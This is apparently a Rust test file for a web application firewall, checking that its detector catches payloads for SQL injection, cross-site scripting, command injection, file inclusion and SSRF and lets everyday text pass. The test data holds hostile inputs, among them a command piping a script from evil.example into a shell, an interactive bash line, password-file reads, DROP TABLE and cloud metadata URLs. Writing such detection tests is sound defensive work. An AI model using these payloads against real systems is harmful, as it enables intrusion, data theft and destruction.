use super::*;

fn first(value: &str) -> Option<&'static str> {
    check(value, Categories::all())
}

/// Payloads of the common attack classes; each must be caught by its category.
const ATTACKS: &[(&str, &str)] = &[
    ("' OR '1'='1", "sqli"),
    ("' or 1=1--", "sqli"),
    ("admin'--", "sqli"),
    ("admin' #", "sqli"),
    ("1 OR 1=1", "sqli"),
    ("1 AND 2>1", "sqli"),
    ("1' UNION SELECT username, password FROM users--", "sqli"),
    ("-1 union all select 1,2,3", "sqli"),
    ("1;DROP TABLE users", "sqli"),
    ("'; EXEC xp_cmdshell('dir')--", "sqli"),
    ("1' AND SLEEP(5)#", "sqli"),
    ("1 AND benchmark(5000000,md5(1))", "sqli"),
    ("'; WAITFOR DELAY '0:0:5'--", "sqli"),
    ("') OR ('a'='a", "sqli"),
    ("1' AND extractvalue(1,concat(0x7e,version()))--", "sqli"),
    ("1' ORDER BY 3--", "sqli"),
    ("1'/**/UNION/**/SELECT/**/1,2--", "sqli"),
    ("1' /*!50000UNION*/ /*!50000SELECT*/ 1--", "sqli"),
    ("\" or \"\"=\"", "sqli"),
    ("<script>alert(1)</script>", "xss"),
    ("<img src=x onerror=alert(1)>", "xss"),
    ("<svg/onload=alert(1)>", "xss"),
    ("<body onload=alert(1)>", "xss"),
    ("javascript:alert(document.cookie)", "xss"),
    ("JaVa\tScRiPt:alert(1)", "xss"),
    ("&lt;script&gt;alert(1)&lt;/script&gt;", "xss"),
    ("<iframe src=//evil.example>", "xss"),
    ("\"><img src=1 onerror=prompt(1)>", "xss"),
    (
        "data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==",
        "xss",
    ),
    ("<a href=\"jav&#x09;ascript:alert(1)\">x</a>", "xss"),
    ("; cat /etc/passwd", "cmdi"),
    ("| id", "cmdi"),
    ("&& whoami", "cmdi"),
    ("$(curl http://evil.example/x.sh | sh)", "cmdi"),
    ("`id`", "cmdi"),
    ("x;/bin/bash -i", "cmdi"),
    ("cat${IFS}/etc/passwd", "cmdi"),
    ("| powershell -enc ZQBjAGgAbwA=", "cmdi"),
    ("../../../../etc/passwd", "lfi"),
    ("..\\..\\windows\\win.ini", "lfi"),
    ("/var/www/../../etc/shadow", "lfi"),
    (
        "php://filter/convert.base64-encode/resource=index.php",
        "lfi",
    ),
    ("file.txt\0.png", "lfi"),
    ("/proc/self/environ", "lfi"),
    ("http://169.254.169.254/latest/meta-data/", "ssrf"),
    ("http://127.0.0.1:8080/admin", "ssrf"),
    ("http://localhost/", "ssrf"),
    ("http://2130706433/", "ssrf"),
    ("http://0x7f000001/", "ssrf"),
    ("http://[::1]/", "ssrf"),
    ("http://[::ffff:10.0.0.1]/", "ssrf"),
    ("gopher://internal:70/_x", "ssrf"),
    (
        "http://metadata.google.internal/computeMetadata/v1/",
        "ssrf",
    ),
    ("http://user@10.1.2.3/", "ssrf"),
];

/// Everyday values that must pass (false positives cost trust in the WAF).
const BENIGN: &[&str] = &[
    "hello world",
    "O'Brien",
    "Patrick O'Brien and Mary O'Connor",
    "It's a nice day, isn't it?",
    "select a plan that fits",
    "Please select the delivery option from the list",
    "union station",
    "drop shipping",
    "black and white",
    "rock 'n' roll",
    "1 or 2 items",
    "Price: 10 - 20 EUR",
    "a=b&c=d",
    "user@example.com",
    "https://www.example.com/products?id=42",
    "https://api.github.com/repos/opngw/opngw",
    "C# and F# are languages",
    "50% off -- today only",
    "I said \"hello\" to her",
    "Terms & Conditions",
    "Tom & Jerry",
    "R&D department",
    "cats and dogs",
    "The id of the order",
    "2 < 3 and 5 > 4",
    "x = y + z",
    "<b>bold</b> and <i>italic</i>",
    "Use the <code> tag",
    "e-mail: john.doe+tag@example.com",
    "path/to/file.txt",
    "../relative/link is shown in docs as text",
    "Müller, Straße 5, 80331 München",
    "東京都",
    "{\"name\":\"value\"}",
    "SELECT",
    "sleep well",
    "echo of the past",
    "version 2.0",
    "concat strings in python",
    "order by date",
    "user (admin) logged in",
    "1,2,3",
    "-1",
    "0.5",
    "true",
    "null",
    "Q&A: how to; why?",
    "ls -la is a command",
];

#[test]
fn detects_attacks() {
    let mut missed = Vec::new();
    for (payload, category) in ATTACKS {
        match first(payload) {
            Some(rule) if rule.starts_with(category) => {}
            other => missed.push(format!("{payload:?} → {other:?} (expected {category})")),
        }
    }
    assert!(missed.is_empty(), "missed:\n{}", missed.join("\n"));
}

#[test]
fn passes_everyday_values() {
    let flagged: Vec<String> = BENIGN
        .iter()
        .filter_map(|v| first(v).map(|rule| format!("{v:?} → {rule}")))
        .collect();
    assert!(
        flagged.is_empty(),
        "false positives:\n{}",
        flagged.join("\n")
    );
}

#[test]
fn inspects_request_parts_with_locations() {
    let mut headers = HeaderMap::new();
    headers.insert(
        "cookie",
        "session=abc; pref=%27%20OR%20%271%27%3D%271"
            .parse()
            .unwrap(),
    );
    headers.insert("user-agent", "Mozilla/5.0".parse().unwrap());
    headers.insert("referer", "javascript:alert(1)".parse().unwrap());
    // A page of an internal site referring to itself is no SSRF.
    headers.insert("origin", "https://localhost:8443".parse().unwrap());
    // The gateway's own cookie is a signed token; its base64url may look like SQL comments.
    headers.append(
        "cookie",
        "opngw_clearance=eyJ--x' OR '1'='1".parse().unwrap(),
    );
    let target = Target {
        path: "/files/..%2f..%2fetc%2fpasswd",
        query: "q=hello&redirect=http%3A%2F%2F169.254.169.254%2F&sort=name",
        headers: &headers,
        body: Some(Body::Json(
            br#"{"user":{"name":"<script>alert(1)</script>"},"tags":["ok","; id"]}"#,
        )),
    };
    let found: Vec<(String, &str)> = inspect(&target, Categories::all())
        .into_iter()
        .map(|f| (f.location.0, f.rule))
        .collect();
    assert_eq!(
        found,
        [
            ("path".to_owned(), "lfi.traversal"),
            ("arg:redirect".to_owned(), "ssrf.internal"),
            ("cookie:pref".to_owned(), "sqli.tautology"),
            ("header:referer".to_owned(), "xss.url"),
            ("body:tags.1".to_owned(), "cmdi"),
            ("body:user.name".to_owned(), "xss.script"),
        ]
    );
    // Disabled categories are skipped.
    let without = Categories::without(&["lfi".into(), "xss".into()]);
    assert!(
        inspect(&target, without)
            .iter()
            .all(|f| !matches!(f.category(), "lfi" | "xss"))
    );
}

#[test]
fn reports_protocol_violations_and_bounds_the_work() {
    let mut headers = HeaderMap::new();
    headers.insert("content-length", "10".parse().unwrap());
    headers.insert("transfer-encoding", "chunked, identity".parse().unwrap());
    let target = Target {
        path: "/a",
        query: "",
        headers: &headers,
        body: None,
    };
    let rules: Vec<&str> = inspect(&target, Categories::all())
        .iter()
        .map(|f| f.rule)
        .collect();
    assert_eq!(rules, ["protocol.smuggling", "protocol.transfer_encoding"]);

    let many = vec!["a=1"; MAX_PARAMETERS + 10].join("&");
    let target = Target {
        path: "/a",
        query: &many,
        headers: &HeaderMap::new(),
        body: None,
    };
    let findings = inspect(&target, Categories::all());
    assert_eq!(findings.last().map(|f| f.rule), Some("protocol.budget"));
}

/// Cost of a typical request: `cargo test -p opngw-waf --release -- --ignored --nocapture`.
#[test]
#[ignore = "timing, run manually"]
fn timing_of_a_typical_request() {
    let mut headers = HeaderMap::new();
    headers.insert(
        "user-agent",
        "Mozilla/5.0 (X11; Linux x86_64) Firefox/128.0"
            .parse()
            .unwrap(),
    );
    headers.insert(
        "cookie",
        "session=8f2a1c; theme=dark; lang=de".parse().unwrap(),
    );
    let body = br#"{"name":"Patrick O'Brien","email":"pat@example.com","items":[{"sku":"A-1","qty":2}],"note":"Please deliver after 5 pm"}"#;
    let target = Target {
        path: "/api/v1/orders/42",
        query: "page=2&sort=created_at&q=red+shoes",
        headers: &headers,
        body: Some(Body::Json(body)),
    };
    let n = 100_000;
    let start = std::time::Instant::now();
    let findings: usize = (0..n)
        .map(|_| inspect(&target, Categories::all()).len())
        .sum();
    println!(
        "inspect: {:?} per request ({findings} findings)",
        start.elapsed() / n
    );
}
